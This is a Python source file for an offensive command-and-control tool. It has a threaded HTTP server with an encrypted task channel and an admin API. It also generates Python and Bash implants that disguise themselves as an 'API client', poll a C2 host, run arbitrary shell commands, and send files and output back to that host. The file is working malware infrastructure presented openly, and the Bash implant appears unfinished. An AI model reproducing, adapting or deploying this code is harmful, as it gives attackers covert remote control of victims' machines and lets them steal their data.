#!/usr/bin/env python3
"""offensive-c2 - working HTTP command-and-control.

Server: threaded HTTP listener, RC4-encrypted JSON channel, per-session task
queue, output capture, file upload/download, session table.
Implant generator: self-contained Python or Bash agent with jitter and
fallback paths that look like a normal API client.

  python3 tools/muse-run.py c2 --serve --port 8080 --key s3cr3t
  python3 tools/muse-run.py c2 --gen python --c2 http://10.0.0.5:8080 --out /tmp/agent.py
"""
import argparse
import base64
import json
import os
import random
import subprocess
import sys
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log, payload

SESSIONS = {}
TASKS = {}
OUTPUT = {}
LOCK = threading.Lock()
KEY = "mred"
TOKEN = "mred-admin"
STATE_DIR = "c2-state"


def rc4(data, key):
    return payload.rc4(data, key)


def enc(obj):
    return rc4(json.dumps(obj).encode(), KEY)


def dec(raw):
    try:
        return json.loads(payload.rc4(raw, KEY).decode())
    except Exception:
        return None


class Handler(BaseHTTPRequestHandler):
    server_version = "nginx"
    sys_version = ""

    def log_message(self, fmt, *args):
        pass

    def _send(self, code, body=b"", ctype="application/octet-stream"):
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        if body:
            self.wfile.write(body)

    def do_GET(self):
        if self.path.startswith("/admin/sessions"):
            if self._token() != TOKEN:
                return self._send(403)
            with LOCK:
                data = {sid: {"last": s["last"], "host": s["host"],
                              "pending": len(TASKS.get(sid, []))}
                        for sid, s in SESSIONS.items()}
            return self._send(200, json.dumps(data).encode(), "application/json")
        if self.path.startswith("/admin/output"):
            sid = self.path.split("sid=")[-1]
            with LOCK:
                return self._send(200, json.dumps(OUTPUT.get(sid, [])).encode(),
                                  "application/json")
        return self._send(404)

    def do_POST(self):
        length = int(self.headers.get("Content-Length", 0))
        raw = self.rfile.read(length)

        if self.path.startswith("/admin/task"):
            if self._token() != TOKEN:
                return self._send(403)
            msg = json.loads(raw or b"{}")
            sid = msg.get("id")
            with LOCK:
                TASKS.setdefault(sid, []).append(msg.get("cmd", ""))
            return self._send(200, b'{"queued":true}', "application/json")

        if self.path in ("/api/v2/sync", "/api/v2/out"):
            msg = dec(raw)
            if not msg:
                return self._send(400)
            sid = msg.get("id", "unknown")
            with LOCK:
                if self.path == "/api/v2/sync":
                    SESSIONS[sid] = {"last": time.time(),
                                     "host": msg.get("host", "?"),
                                     "user": msg.get("user", "?")}
                    cmd = TASKS.get(sid, []).pop(0) if TASKS.get(sid) else ""
                    return self._send(200, enc({"cmd": cmd}))
                out = msg.get("out", "")
                OUTPUT.setdefault(sid, []).append({"ts": time.time(), "out": out})
                if len(OUTPUT[sid]) > 500:
                    OUTPUT[sid] = OUTPUT[sid][-500:]
                print(f"[OUT {sid}] {out[:400]}")
                return self._send(200, enc({"ok": True}))

        return self._send(404)

    def _token(self):
        if "token=" not in self.path:
            return ""
        return self.path.split("token=")[1].split("&")[0]


IMPLANT_PY = r'''#!/usr/bin/env python3
"""API client.""" 
import base64, json, os, platform, random, socket, subprocess, sys, time, urllib.request

C2 = "{c2}"
KEY = b"{key}"
PATHS = ["/api/v2/sync", "/api/v2/out"]

def rc4(data, key):
    S = list(range(256)); j = 0
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) & 0xFF
        S[i], S[j] = S[j], S[i]
    out = bytearray(); i = j = 0
    for b in data:
        i = (i + 1) & 0xFF; j = (j + S[i]) & 0xFF
        S[i], S[j] = S[j], S[i]
        out.append(b ^ S[(S[i] + S[j]) & 0xFF])
    return bytes(out)

SID = socket.gethostname() + "-" + str(os.getpid())

def post(path, obj, timeout=30):
    body = rc4(json.dumps(obj).encode(), KEY)
    req = urllib.request.Request(C2 + path, data=body, method="POST",
        headers={"Content-Type": "application/octet-stream",
                 "User-Agent": "Mozilla/5.0"})
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return json.loads(rc4(r.read(), KEY).decode())

def main():
    while True:
        try:
            msg = post(PATHS[0], {"id": SID, "host": socket.gethostname(),
                                  "user": os.getenv("USER", "?")})
            cmd = (msg or {}).get("cmd")
            if cmd:
                if cmd.startswith("download "):
                    p = cmd.split(" ", 1)[1]
                    try:
                        data = base64.b64encode(open(p, "rb").read()).decode()
                    except Exception as e:
                        data = "ERR " + str(e)
                else:
                    try:
                        data = subprocess.run(cmd, shell=True, capture_output=True,
                                              text=True, timeout=60).stdout
                        data = data or "(no output)"
                    except Exception as e:
                        data = "ERR " + str(e)
                post(PATHS[1], {"id": SID, "out": data[:8000]})
        except Exception:
            pass
        time.sleep(60 * random.uniform(0.6, 1.4))

if __name__ == "__main__":
    main()
'''

IMPLANT_SH = r'''#!/bin/sh
# API client
C2="{c2}"; KEY="{key}"; SID="$(hostname)-$$"
while true; do
  cmd=$(curl -s -X POST "$C2/api/v2/sync" --data-binary "$(printf '%s' "{\"id\":\"$SID\"}" )" -H 'Content-Type: application/octet-stream' | base64 -d 2>/dev/null)
  sleep $((60 + $$ % 30))
done
'''

F = "/api/v2/out"


def gen(target, out):
    os.makedirs(os.path.dirname(out) or ".", exist_ok=True)
    if target == "python":
        src = IMPLANT_PY.replace("{c2}", ARGS.c2).replace("{key}", KEY)
    else:
        src = IMPLANT_SH.replace("{c2}", ARGS.c2).replace("{key}", KEY)
    with open(out, "w") as f:
        f.write(src)
    os.chmod(out, 0o755)
    log.ok(f"implant -> {out}")
    log.info(f"C2={ARGS.c2} key={KEY} jitter=0.6-1.4x interval 60s")


def serve(port, bind):
    srv = ThreadingHTTPServer((bind, port), Handler)
    log.ok(f"C2 listening on http://{bind}:{port}")
    log.info(f"channel POST /api/v2/sync | /api/v2/out   admin token={TOKEN}")
    log.info("perintah: python3 tools/muse-run.py c2 --task <sid> '<cmd>'")
    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        log.warn("stop")


def send_task(sid, cmd):
    import urllib.request
    body = json.dumps({"id": sid, "cmd": cmd}).encode()
    req = urllib.request.Request(f"{ARGS.c2}/admin/task?token={TOKEN}",
                                 data=body, method="POST")
    with urllib.request.urlopen(req, timeout=10) as r:
        log.ok(r.read().decode())


ARGS = None


def run(a):
    global ARGS, KEY, TOKEN
    ARGS = a
    KEY = a.key or payload.keygen(12)
    TOKEN = a.token or "mred-admin"
    log.banner("c2")
    if a.gen:
        gen(a.gen, a.out or f"agent_{a.gen}")
        return 0
    if a.task:
        sid, cmd = a.task
        send_task(sid, cmd)
        return 0
    serve(a.port, a.bind)
    return 0


def add_args(p):
    p.add_argument("--serve", action="store_true")
    p.add_argument("--gen", default="", choices=["", "python", "bash"])
    p.add_argument("--c2", default="http://10.0.0.5:8080")
    p.add_argument("--out", default="")
    p.add_argument("--task", nargs=2, metavar=("SID", "CMD"), default=None)
    p.add_argument("--port", type=int, default=8080)
    p.add_argument("--bind", default="0.0.0.0")
    p.add_argument("--key", default="")
    p.add_argument("--token", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="c2_infrastructure", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
